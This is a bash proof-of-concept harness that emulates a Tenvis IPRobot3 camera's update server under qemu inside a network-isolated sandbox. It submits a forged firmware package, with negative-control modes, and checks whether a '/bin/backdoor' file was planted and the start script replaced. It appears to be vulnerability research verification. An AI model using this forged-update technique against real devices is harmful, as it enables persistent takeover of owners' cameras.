#!/usr/bin/env bash
# Run the vendor update chain of B10-05 (Tenvis IPRobot3, ARMv5TE) unmodified under qemu-user.
# usage: run_poc.sh <mode>      (run after build.sh)
#   mode 0: admin session (privilege 15) + forged package with the fixed trailer -> expected: accepted,
#           vendor `upgrade` ELF unpacks it over /
#   mode 1: user session (privilege 3)                                         -> expected 403 "Username or Password error!"
#   mode 2: admin + trailer whose flag word is wrong                           -> expected "upload: verify failed!"
#   mode 3: admin + trailer of type 0x1001 (restore)                           -> expected "upload: verify failed!"
set -u
cd "$(dirname "$0")"
M=${1:?mode}
D=run/m$M
mkdir -p $D jail1/log
python3 -I make_pkg.py $D "$M" | tee $D/package.txt
cp $D/body.bin jail1/poc/body.bin
# reset the writable areas of the jail to the shipped state
chmod -R u+rwX jail1/bin jail1/mnt/mtd 2>/dev/null
rm -rf jail1/bin jail1/mnt/mtd
cp -a seed/bin jail1/bin
cp -a seed/mnt/mtd jail1/mnt/mtd
# bytes of the body that the HTTP layer had already received with the request head:
# the whole multipart part header, no package bytes
PRE=$(python3 -I -c "import sys;b=open(sys.argv[1],'rb').read();print(b.index(b'\r\n\r\n')+4)" $D/body.bin)
rm -f $D/stage.log $D/after.txt
{
  echo "\$ qemu-arm -L / -E LD_PRELOAD=/drv.so -E LD_LIBRARY_PATH=/mnt/mtd/ipc /mnt/mtd/ipc/ipc_server   # POC_MODE=$M, POC_PRE=$PRE"
  echo "# inside: bwrap --unshare-user --unshare-pid --unshare-net --unshare-ipc --unshare-uts --ro-bind jail1 / --dev /dev --tmpfs /tmp \\"
  echo "#         --bind jail1/mnt/mtd/ipc /mnt/mtd/ipc --bind jail1/bin /bin --setenv PATH /bin"
} > $D/stage.log
bwrap --unshare-user --unshare-pid --unshare-net --unshare-ipc --unshare-uts --die-with-parent --new-session \
  --ro-bind jail1 / --dev /dev --tmpfs /tmp --bind jail1/mnt/mtd/ipc /mnt/mtd/ipc --bind jail1/bin /bin \
  --chdir / --setenv PATH /bin --setenv POC_MODE "$M" --setenv POC_BODY /poc/body.bin --setenv POC_PRE "$PRE" \
  -- /qemu-arm -L / -E LD_PRELOAD=/drv.so -E LD_LIBRARY_PATH=/mnt/mtd/ipc /mnt/mtd/ipc/ipc_server >> $D/stage.log 2>&1
echo "[drv] qemu-arm exit status: $?" >> $D/stage.log
{
  echo "### files in the emulated root changed by the run (compared with the shipped state in seed/)"
  for f in bin/backdoor mnt/mtd/ipc/run mnt/mtd/ipc/tmpfs/upgrade.zip; do
    if [ -e jail1/$f ]; then
      if [ -e seed/$f ]; then s="same as shipped"; cmp -s jail1/$f seed/$f || s="DIFFERENT from shipped"; else s="NEW (not in the shipped image)"; fi
      echo "$f: $(stat -c '%A %s bytes' jail1/$f), $s, sha256=$(sha256sum jail1/$f | cut -c1-16)..."
    else
      echo "$f: absent"
    fi
  done
  echo "--- sha256 of the attacker zip the package was built from: $(sha256sum $D/payload.zip | cut -c1-16)... (payload.zip, $(stat -c %s $D/payload.zip) bytes)"
  echo "--- sha256 of the shipped start script (seed/mnt/mtd/ipc/run): $(sha256sum seed/mnt/mtd/ipc/run | cut -c1-16)..."
  echo "--- /bin/backdoor:"; cat jail1/bin/backdoor 2>/dev/null | sed 's/^/    /'
  echo "--- /mnt/mtd/ipc/run (first 4 lines):"; head -4 jail1/mnt/mtd/ipc/run 2>/dev/null | sed 's/^/    /'
} > $D/after.txt 2>&1
cat $D/stage.log
echo
cat $D/after.txt
